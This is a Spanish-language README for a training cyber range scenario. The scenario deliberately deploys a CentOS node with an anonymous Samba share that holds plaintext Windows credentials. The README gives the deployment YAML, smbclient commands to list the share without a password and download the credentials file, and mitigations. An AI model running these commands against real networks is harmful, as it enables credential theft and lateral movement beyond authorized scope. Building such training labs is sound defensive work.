# Vulnerabilidad 6 — Movimiento Lateral

**Nodo:** linux-target (CentOS 7)  ·  **Responsable:** Martha Denisse Lara Xocuis  ·  **Tipo:** Movimiento lateral  ·  **CWE-522** (credenciales mal protegidas)

## Qué es
Ocurre cuando un atacante, tras lograr un acceso inicial, explota fallas en servicios internos, protocoolos o configuraciones de identidad para saltar de un host a otro dentro de la red.
Por ejemplo, implementaciones mal configuradas o vulnerables de SNMP, SMB o NFS pueden abrir rutas de acceso.

En sete caso, linux expone un recurso compartido Samba (backup) accesible como invitado **sin contraseña**. Dentro hay un archivo con las credenciales del nodo Windows, así el atacante lee y **pivota** a Windows (movimiento lateral).

## Cómo se despliega
- Archivos de esta carpeta que se suben con `copy_content`:
  - `setup.sh` → a `/root`
  - `app.php` (ejemplo) → a `/tmp`
- `execute_program` corre `setup.sh`, que la deja lista.

## Bloque para el `cyber_range.yml` (nodo linux-target)
```yaml
- copy_content:
  - src: /home/TU_USUARIO/Automated-Cyberrange-Cyris/vulns/linux/06_mov_lateral_smb/setup.sh
    dst: /root
- execute_program:
  - program: /root/setup.sh
    interpreter: bash
```

## Cómo explotarla
```bash
# listar shares sin credenciales
smbclient -L //<IP_LINUX>/ -N
# conectarse al share abierto y leer las credenciales
smbclient //<IP_LINUX>/backup -N -c 'get credenciales_windows.txt'
cat credenciales_windows.txt      # -> soporte / 123456 (del Windows)
# luego: usar esas creds contra el Windows
```

## Mitigación
Quitar `guest ok`, exigir autenticación, no guardar credenciales en texto plano, segmentar la red.